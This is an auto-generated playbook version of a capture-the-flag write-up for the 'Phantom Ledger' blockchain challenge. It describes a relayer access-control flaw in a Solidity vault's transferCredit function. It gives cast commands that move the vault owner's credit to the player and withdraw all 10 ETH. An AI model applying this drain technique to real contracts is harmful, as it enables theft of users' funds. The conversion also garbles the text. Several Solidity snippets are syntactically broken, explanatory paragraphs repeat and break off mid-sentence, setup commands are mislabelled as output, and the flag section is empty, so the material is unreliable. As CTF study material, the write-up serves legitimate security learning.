# Phantom Ledger

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A40EF1D04048E3FE`
> Repository: hax1ng/compfest-ctf-2026
> Original path: blockchain/phantom-ledger/README.md
> Source: https://github.com/hax1ng/compfest-ctf-2026/blob/aa0743c843bd72a77c79b2bfd77c1d32521d75bb/blockchain/phantom-ledger/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

A cutting-edge DeFi vault called PhantomVault has been deployed... It supports gasless meta-transactions, allowing users to deposit ETH and authorize withdrawals through signed messages submitted by a trusted relayer. The vault holds 10 ETH. Your mission: drain it. We're given two Solidity contracts (PhantomVault.sol, Setup.sol) and RPC credentials to a live chain instance. Win condition: Setup.isSolved() returns true, which happens when the vault's real ETH balance hits zero.

## Concept

Reproduce the documented solution for Phantom Ledger and recover the flag.

## Objective

Reproduce the documented solution for Phantom Ledger and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 4/4 snippets parsed; none executed.

## Indicators

- Initial Analysis
- Initial Analysis (command 2)
- The Vulnerability / Core Concept
- The Vulnerability / Core Concept (command 2)

## Tools

curl

## Phases

### analysis: Initial Analysis

The contract surface looks intimidating at first glance. PhantomVault ships with: A deposit / withdraw path with a nonReentrant guard A relayWithdraw function for gasless meta-transactions — full EIP-191 message hashing, ecrecover, nonce replay tracking, and fee logic A transferCredit function for moving internal accounting balances between addresses A timelock for changing the relayer (proposeRelayer / confirmRelayerChange) The flag name (cr0ss_funct10n_r33ntr4ncy_w1th_ecdsa_m4ll3ab1l1ty) nudge

Documented artifact:
// Setup.sol
constructor(address _player) payable {
    vault = new (_player, _player);
}

### analysis: Initial Analysis (command 2)

The contract surface looks intimidating at first glance. PhantomVault ships with: A deposit / withdraw path with a nonReentrant guard A relayWithdraw function for gasless meta-transactions — full EIP-191 message hashing, ecrecover, nonce replay tracking, and fee logic A transferCredit function for moving internal accounting balances between addresses A timelock for changing the relayer (proposeRelayer / confirmRelayerChange) The flag name (cr0ss_funct10n_r33ntr4ncy_w1th_ecdsa_m4ll3ab1l1ty) nudge

Documented artifact:
// PhantomVault constructor
constructor(address _relayer, address _feeRecipient) payable {
    owner = msg.sender;   //  0) {
        balances[msg.sender] += msg.value; // <- 10 ETH credited to Setup
    }
}

### analysis: The Vulnerability / Core Concept

The vulnerable function is transferCredit: The access check has a fatal flaw: it allows the call when msg.sender == relayer, with no restriction on which from address is supplied. A legitimate relayer model means "I can submit signed authorizations on behalf of users." What this code actually implements is "I can unilaterally move any user's balance to any destination." Those are very different things. Because Setup made our player wallet the relayer, we can call: This is authorized. No signatur

Documented artifact:
function transferCredit(address from, address to, uint256 amount) external {
    require(msg.sender == from || msg.sender == relayer, "Not authorized");
    require(balances[from] >= amount, "Insufficient credit");

    balances[from] -= amount;
    balances[to]   += amount;

    emit CreditTransfer(from, to, amount);
}

### analysis: The Vulnerability / Core Concept (command 2)

The vulnerable function is transferCredit: The access check has a fatal flaw: it allows the call when msg.sender == relayer, with no restriction on which from address is supplied. A legitimate relayer model means "I can submit signed authorizations on behalf of users." What this code actually implements is "I can unilaterally move any user's balance to any destination." Those are very different things. Because Setup made our player wallet the relayer, we can call: This is authorized. No signatur

Documented artifact:
transferCredit(from = Setup, to = player, amount = 10 ETH)

### analysis: The Vulnerability / Core Concept (command 3)

The vulnerable function is transferCredit: The access check has a fatal flaw: it allows the call when msg.sender == relayer, with no restriction on which from address is supplied. A legitimate relayer model means "I can submit signed authorizations on behalf of users." What this code actually implements is "I can unilaterally move any user's balance to any destination." Those are very different things. Because Setup made our player wallet the relayer, we can call: This is authorized. No signatur

Documented artifact:
function withdraw(uint256 amount) external nonReentrant {
    require(balances[msg.sender] >= amount, "Insufficient balance");
    balances[msg.sender] -= amount;
    (bool success, ) = payable(msg.sender).("");
    require(success, "ETH transfer failed");
}

### exploitation: Exploitation

The full attack is two cast send calls. Here's the step-by-step logic: Step 1: resolve addresses and amounts cast is Foundry's command-line Ethereum client — think of it as curl for smart contracts. vault() reads the public vault state variable from Setup. owner() reads the vault's owner, which is the Setup contract address. cast balance gives us the vault's actual ETH balance in wei, which equals the credit held by OWNER. Step 2: steal the internal credit We call transferCredit as the player (w

```bash
VAULT="$(cast call --rpc-url "$RPC_URL" "$SETUP_ADDRESS" 'vault()(address)')"
OWNER="$(cast call --rpc-url "$RPC_URL" "$VAULT" 'owner()(address)')"
AMOUNT="$(cast balance --rpc-url "$RPC_URL" "$VAULT")"
```

**Expected:** gives us the vault's actual ETH balance in wei, which equals the credit held by OWNER.

### exploitation: Exploitation (command 2)

The full attack is two cast send calls. Here's the step-by-step logic: Step 1: resolve addresses and amounts cast is Foundry's command-line Ethereum client — think of it as curl for smart contracts. vault() reads the public vault state variable from Setup. owner() reads the vault's owner, which is the Setup contract address. cast balance gives us the vault's actual ETH balance in wei, which equals the credit held by OWNER. Step 2: steal the internal credit We call transferCredit as the player (w

```bash
cast send --rpc-url "$RPC_URL" --private-key "$PRIVATE_KEY" \
    "$VAULT" 'transferCredit(address,address,uint256)' \
    "$OWNER" "$PLAYER_ADDRESS" "$AMOUNT"
```

**Expected:** gives us the vault's actual ETH balance in wei, which equals the credit held by OWNER.

### exploitation: Exploitation (command 3)

The full attack is two cast send calls. Here's the step-by-step logic: Step 1: resolve addresses and amounts cast is Foundry's command-line Ethereum client — think of it as curl for smart contracts. vault() reads the public vault state variable from Setup. owner() reads the vault's owner, which is the Setup contract address. cast balance gives us the vault's actual ETH balance in wei, which equals the credit held by OWNER. Step 2: steal the internal credit We call transferCredit as the player (w

```bash
cast send --rpc-url "$RPC_URL" --private-key "$PRIVATE_KEY" \
    "$VAULT" 'withdraw(uint256)' "$AMOUNT"
```

**Expected:** gives us the vault's actual ETH balance in wei, which equals the credit held by OWNER.

### analysis: Key Commands / Payloads

Expected output:

```bash
# Set environment
export RPC_URL=http://REMOTE_HOST:
export SETUP_ADDRESS=0x
export PRIVATE_KEY=0x

# Run the solve
./solve.sh
```

### analysis: Key Commands / Payloads (command 2)

Expected output:

Documented artifact:
player:       0x
setup:        0x
vault:        0x
vault owner:  0x        # same as setup — Setup is msg.sender at deploy time
relayer:      0x       # our wallet has relayer rights
vault ETH:    10000000000000000000 wei
owner credit: 10000000000000000000 wei
... (two transaction hashes) ...
vault balance: 0 wei
solved: true

### flag_recovery: Flag

Perform the documented Flag step.

Documented artifact:

## Lessons Learned

- Read the deployment script before attacking the contract logic. Setup.sol is
- Relayer != owner of all funds. A relayer's job is to forward signed
- Flag names mislead on purpose. The challenge name and flag string scream ECDSA
- Tools used: Foundry cast — invaluable for

## Source

- Repository: `hax1ng/compfest-ctf-2026`
- Path: `blockchain/phantom-ledger/README.md`
- Commit: `aa0743c843bd72a77c79b2bfd77c1d32521d75bb`
- URL: https://github.com/hax1ng/compfest-ctf-2026/blob/aa0743c843bd72a77c79b2bfd77c1d32521d75bb/blockchain/phantom-ledger/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
